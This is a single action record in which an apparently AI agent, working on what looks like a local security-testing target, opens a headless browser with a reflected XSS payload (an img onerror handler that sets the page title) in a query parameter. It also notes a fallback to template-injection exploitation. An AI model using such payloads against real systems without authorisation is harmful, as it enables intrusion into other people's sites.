# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, headless 页面加载后 img onerror 将 title 置为 XSS_EXEC_OK; 再次失败则转 SSTI 利用路径","directly_call_identifier":"xss_browser_verify_headless","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:4567/generate?number=2\u0026sentence=%3Cimg%20src%3Dx%20onerror%3D%22document.title%3D%27XSS_EXEC_OK%27%22%3E"},"next_movements":[{"id":"xss_browser_verify","op":"doing"}]}
```

